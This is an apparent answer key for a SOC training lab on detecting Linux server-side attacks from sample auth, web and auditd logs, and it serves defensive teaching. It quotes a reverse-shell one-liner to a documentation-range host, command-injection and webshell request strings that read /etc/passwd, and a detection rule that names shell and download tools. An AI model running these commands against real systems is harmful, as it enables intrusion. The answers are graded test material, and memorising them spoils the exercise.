# Answers: Linux Server-Side Attacks — Detection

Course: SOC-200, Module 08. Worked solutions for the build-then-detect lab. Exact PIDs, timestamps and
field values vary with your Docker images, auditd version and the moment you run the generator — the
**shape** of each result is what matters. Live steps run against **your own containers/VM**; triage steps
run against the synthetic `../lab/samples/` logs, which are fabricated for teaching. Defensive scripts
live in `../lab/scripts`; the auditd rules in `../lab/configs`.

---

## Exercise 1 — Prove the telemetry is live

```bash
docker compose up -d
curl -s 127.0.0.1:8080/ >/dev/null            # generate one web request
docker compose logs web | tail                # -> an access-log line
# on your auditd VM:
sudo auditctl -R configs/audit-ssa.rules
sudo auditctl -l                              # confirm the exec/webroot/connect rules loaded
id ; sudo ausearch -k exec -i --start recent  # -> an execve record for `id`
```

**Expected / why.** A stock host has **no auditd execve or file-watch rules** — so the single most
important signal in this module (a web server spawning a command) is *not recorded at all*. After
loading `audit-ssa.rules`, `auditctl -l` shows the `exec`, `webroot`, `netconn` and `idfiles` rules, and
`ausearch -k exec` returns your `id`. Auth and web logs exist by default; auditd does not.

**Deliverable.** One live example line per source, plus the sentence: *`NOT-SET` is not `safe` — without
the execve rule, RCE leaves no process-level trace, however loud the access log is.*

---

## Exercise 2 — Generate and find benign telemetry

```bash
./scripts/gen-benign-telemetry.sh
docker compose logs sshd | grep -E 'Failed|Accepted'
./scripts/triage.sh web  <(docker compose logs web)
ss -tnp | grep 4444          # the localhost reverse-shell socket, while your nc listener is up
```

**Expected mapping** (all tagged `LABSIM-SSA`):

| Artefact created | Where it shows | Tell-tale field |
|------------------|----------------|-----------------|
| 5 wrong passwords then 1 right, user `labuser` | sshd log | a run of `Failed password` **ending in `Accepted password`** from the same source |
| `www/uploads/status.php` copied in | auditd `webroot` (on a VM) / `find www -newer` | a **new `.php`** under the web root, written by the web process |
| `curl .../uploads/status.php` | access log | a hit on an **off-manifest** filename (`/uploads/status.php`) |
| benign `echo` from the marker shell | auditd `exec` (VM) | an `execve` whose **parent is the web server**, running only `echo LABSIM-SSA…` |
| localhost `/dev/tcp/127.0.0.1/4444` probe | `ss -tnp` + auditd `exec` | an **outbound socket** owned by `bash`, and a `bash -c …/dev/tcp…` execve |

**Why it is benign.** The SSH success is to a lab account with a known password; the webshell marker
**ignores all input** and only runs `echo`; the reverse-shell probe connects to **your own** localhost
listener and exits. The *telemetry* matches real attacks; the *actions* compromise nothing.

---

## Exercise 3 — SSH brute force ending in success

`./scripts/triage.sh samples` (or `auth ../lab/samples/auth.log`) gives:

- **`192.0.2.77`** — **12** `Failed password` for `svc-backup` in ~40 s, then at `09:03:41` **`Accepted
  password for svc-backup from 192.0.2.77`** and a session opened. *This is the compromise:* a dense
  failure burst from one IP against one real account, ending in success from that same IP, followed by an
  `sftp` subsystem request.
- **`198.51.100.23`** — 3 `Invalid user` attempts (`admin`, `test`, `oracle`). Those accounts **do not
  exist** and there is **no `Accepted`** — generic internet scan noise, not a compromise.
- `10.10.5.12` — an `Accepted publickey` for `deploy` with **zero prior failures**: normal key-based
  admin login.

**Decisive signal:** failures from one source **followed by `Accepted` from that source**. Raw failure
counts alone are background noise.
**Mitigation:** disable password auth (`PasswordAuthentication no`, key-only), put `sshd` behind a
bastion/VPN, `fail2ban`/rate-limit, MFA. **MITRE T1110.**

---

## Exercise 4 — Scan noise vs. an exploit that landed

From `samples/nginx-access.log`:

- **`203.0.113.77`** (`python-requests`) requests `/.env`, `/wp-login.php`, `/phpmyadmin/`, `/admin/` —
  **all `404`**. A generic vuln scanner; nothing existed, nothing ran. **Noise.**
- **`198.51.100.60`** (`curl/8.5.0`) is the real actor: `GET /search.php?q=test;id` (`200`) — an **OS
  command injection** via the `q=` parameter (the `;id` appended to input) — then `POST /upload.php`
  (`200`), then repeated `GET /uploads/status.php?cmd=…` (`200`).

**Endpoint + parameter:** `search.php`, parameter **`q`**, injected with `;id`.
**What proves it ran:** the access log only shows the *request*. Proof of execution is the **auditd
`execve` at `09:42:30` with `ppid=711` (php-fpm)** running `sh -c id` (Exercise 5), and the error log line
at the same second (`shell_exec(): called on tainted input in /var/www/html/search.php`). *Without the
execve, a scary request is a scan, not a compromise.*

---

## Exercise 5 — Prove the RCE with auditd

The decisive record in `samples/auditd-execve.log`:

```
time->Wed Nov 20 09:42:30 2026
type=SYSCALL syscall=execve success=yes ppid=711 pid=5120 auid=4294967295 uid=33 gid=33 comm="sh" exe="/usr/bin/dash"
type=EXECVE  a0="sh" a1="-c" a2="id"
```

- **`ppid=711` → php-fpm** — a *web server spawned a shell*. This is the whole detection.
- **`comm="sh"`, args `-c id`** — it ran a command, not served a file.
- **`uid=33` = `www-data`** — as the web service account.
- **`auid=4294967295` (unset)** — **no login session behind it**; it did not descend from an interactive
  login. Contrast the benign `ls` record: `ppid`=bash, **`auid=1000`** (a real login for user `deploy`).

**Correlation:** the `09:42:30` execve matches the `09:42:30` `GET /search.php?q=test;id` access line to
the second — request → execution proven.
**Not alerts:** the `ls` (parent bash, real auid) is interactive admin; the `logrotate` (parent `cron`,
`uid=0`/`auid=0`) is scheduled maintenance — neither has a *web-server* parent. **MITRE T1190.**

---

## Exercise 6 — Webshell drop

- **Off-manifest:** `www/index.php` declares the only real endpoints (`/index.php`, `/about.php`).
  `/uploads/status.php` is not one of them, lives in a normally-static `uploads/` dir, and has a
  brand-new mtime (`find www -name '*.php' -newermt '-1 day'`).
- **Creation:** the auditd `webroot` record at `09:42:48` —
  `openat … name="/var/www/html/uploads/status.php" nametype=CREATE`, written by `php-fpm` (via the
  `POST /upload.php`). The error log echoes `upload saved to …/uploads/status.php`.
- **In use:** access-log hits `09:43:11 / 09:43:40 / 09:44:05` to `/uploads/status.php?cmd=id|uname|cat
  /etc/passwd`, each re-spawning a command (the `ppid=711` execve records for `id`, `cat`). The
  **repeating** `cmd=` hits from one source confirm a live shell, not a one-off.

**Mitigation:** mount the web root **read-only** and `uploads/` **`noexec`**; deny the PHP interpreter in
upload dirs; file-integrity monitoring (AIDE) against the deployment manifest. **MITRE T1505.003.**

---

## Exercise 7 — Reverse shell: execve + outbound socket

Sample record at `09:44:30`:

```
execve ppid=711 uid=33 auid=4294967295 comm="bash"
  a0="bash" a1="-c" a2="bash -i >& /dev/tcp/203.0.113.200/4444 0>&1"
```

- The `bash -c` with **`/dev/tcp/203.0.113.200/4444`** is a classic reverse-shell one-liner; destination
  **`203.0.113.200:4444`**.
- Same fingerprint as the RCE: **web-server parent, `www-data`, `auid=unset`**.
- **The matching socket:** in Exercise 2 you produced the shape against your own listener — `ss -tnp`
  shows an ESTABLISHED socket owned by `bash` to `127.0.0.1:4444`. On a real host it would be the
  external destination above.

**Why it is the anomaly:** a web server **accepts** inbound connections; it does **not initiate**
outbound ones to arbitrary hosts/high ports. `execve(bash -i …/dev/tcp…)` **plus** an outbound socket
from a server process is the reverse shell. **Mitigation:** default-deny **egress** (allow-list mirrors/
APIs), AppArmor/SELinux confinement of the web stack, EDR execve rules. **MITRE T1059.004.**

---

## Exercise 8 — Capstone: correlation rule and matrix

**Correlation pseudo-rule (RCE / webshell):**

```
WHEN   auditd execve where resolve(ppid).comm in (php-fpm, nginx, apache2, httpd)
       AND comm in (sh, bash, dash, id, uname, whoami, curl, wget, nc, python, python3, perl)
       AND auid = unset (4294967295)
AND    within 5s on the same host an access-log request to a .php NOT in <app manifest>
          (and/or carrying a cmd=/c= parameter)
THEN   alert "web RCE / webshell execution (T1190/T1505.003)"
```

Against `samples/` this fires on the `09:42:30` injection and the `09:43:11–09:44:05` webshell hits (each
with a `ppid=711` execve) and **not** on the `203.0.113.77` 404 scan (no execve), the benign `ls` (bash
parent, real auid) or `logrotate` (cron parent). On your live lab, the generator's benign marker fires it
once (the `echo` execve under php) — proving the rule works end-to-end.

**Matrix (representative; your IDs/fields may vary):**

| Technique | MITRE | Unavoidable artefact | Data source | Detection logic | Mitigation | Status |
|-----------|-------|----------------------|-------------|-----------------|------------|--------|
| SSH brute force / spray | T1110 | Failure burst ending in success | `auth.log` / journald | Many `Failed password` from one IP **then `Accepted`** from it | Key-only auth; bastion; fail2ban; MFA | [reproduced] |
| Web app exploitation → RCE | T1190 | Web-server process with a shell child | auditd `execve` + access log | `execve` PPID = web server, `auid=unset`, correlated to the request | Patch; input validation; least-priv; seccomp/AppArmor | [reproduced] (samples for auditd) |
| Webshell drop | T1505.003 | New off-manifest `.php` + its repeated use | auditd `webroot` + access log | Web-root write of a `.php` not in manifest; repeating `cmd=` hits | Read-only/`noexec` root; FIM; deny interp in uploads | [reproduced] |
| Reverse shell / C2 | T1059.004 | Shell interpreter + outbound socket | auditd `execve` + `ss`/netflow | `bash -c …/dev/tcp…` from server parent + outbound ESTABLISHED | Egress default-deny; confinement; EDR | [reproduced] (localhost shape) |
| Vulnerable-daemon exploit | T1190 | Daemon crash/restart + child process | journald unit + auditd | Service anomaly correlated with an `execve` whose parent is that daemon | Patch; firewall mgmt ports; strong auth | [reasoned from samples] |

Mark each row honestly by whether you produced it in your lab (1–7) or only reasoned it from a sample
(the vulnerable-daemon row; the auditd execve half if you had no Linux/auditd host).

---

## Self-check quiz

1. Name the five Linux telemetry sources that record a server-side attack.
2. What is the single most reusable server-side RCE signal, and which auditd fields express it?
3. You see 400 `Failed password` events for `root` from one IP overnight and **no** `Accepted`. Alert or
   not — and what one additional line would change your answer?
4. An access log shows `GET /x.php?cmd=;cat+/etc/passwd` returning `200`. Is this proof of compromise?
   What proves it?
5. What does `auid=4294967295` mean, and why does it help you tell a web-spawned command from an admin's?
6. Given an auditd `execve` of `id`, what is the *first* field you resolve, and why?
7. How do you distinguish a dropped webshell from a legitimate application `.php`?
8. Why is an **outbound** connection from `nginx`/`www-data` suspicious when an inbound one is normal?
9. Why does "auditd was never configured" matter more than "rsyslog was never configured" for RCE?
10. Give the MITRE IDs for: web-app exploitation, webshell, reverse shell, SSH brute force.

### Answers

1. **Auth logs** (sshd → `/var/log/auth.log`/journald), **web access logs**, **web error logs**, **auditd
   `execve`** records, and **file creation in web roots** (plus outbound-socket evidence via `ss`/netflow).
2. **A web-server/daemon process with a shell or tool child** — the auditd `execve` whose **`ppid`**
   resolves to `php-fpm`/`nginx`/`apache2`, with `comm`=`sh`/`bash`/etc., `uid`=`www-data`, `auid=unset`.
3. **Not a high-priority alert on its own** — failures without a success are internet background noise.
   An **`Accepted password` from that same IP** would flip it to a confirmed brute-force compromise.
4. **No.** The access log only proves the request was *sent*. Proof it *ran* is a correlated **auditd
   `execve` with a web-server parent** at the same timestamp (and often an error-log entry). Scanners fill
   logs with such requests that never execute.
5. It is `auid` **unset** — **no login session behind the process**. A command spawned by RCE through the
   web server has no interactive login, so `auid=unset`; an admin's `sudo`/shell command carries a real
   login id (e.g. `auid=1000`). It separates web-spawned execution from human activity.
6. The **`ppid`** (parent) — an `execve` of `id` is meaningless until you know *who launched it*; a bash
   parent is an admin, a `php-fpm` parent is RCE.
7. Diff the web root against the **known deployment/manifest** (package list, git, baseline hashes): a
   `.php` that is **not in the manifest**, has a **recent mtime**, and sits in a normally-static dir
   (`uploads/`) — especially one being hit with `cmd=` parameters — is the webshell.
8. A web server exists to **accept** inbound connections; it has no legitimate reason to **initiate**
   outbound connections to arbitrary hosts/high ports. An outbound socket from it is the reverse-shell/C2
   signature — baseline the few legitimate egress destinations so the exception is visible.
9. Auth and web logs exist by default (rsyslog/journald capture them), but **auditd has no execve or
   file-watch rules until you add them** — so without configuring auditd, the decisive RCE/webshell
   process signal is simply **not recorded**. For RCE, the missing audit is the missing detection.
10. Web-app exploitation = **T1190**; webshell = **T1505.003**; reverse shell (Unix shell) = **T1059.004**
    (under T1059); SSH brute force = **T1110** (.001 guessing / .003 spraying).
